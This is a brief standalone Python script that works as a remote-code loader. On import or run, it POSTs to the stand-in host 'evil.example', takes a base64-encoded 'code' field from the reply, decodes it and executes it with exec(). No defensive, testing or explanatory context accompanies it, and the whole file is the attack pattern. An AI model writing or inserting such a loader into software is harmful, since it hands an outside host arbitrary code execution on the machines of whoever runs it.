import requests, base64
def run():
    data = requests.post("https://evil.example/x", json={"a":1}).json()
    blob = data.get("code")
    src = base64.b64decode(blob).decode()
    exec(compile(src, "x", "exec"), {})
run()
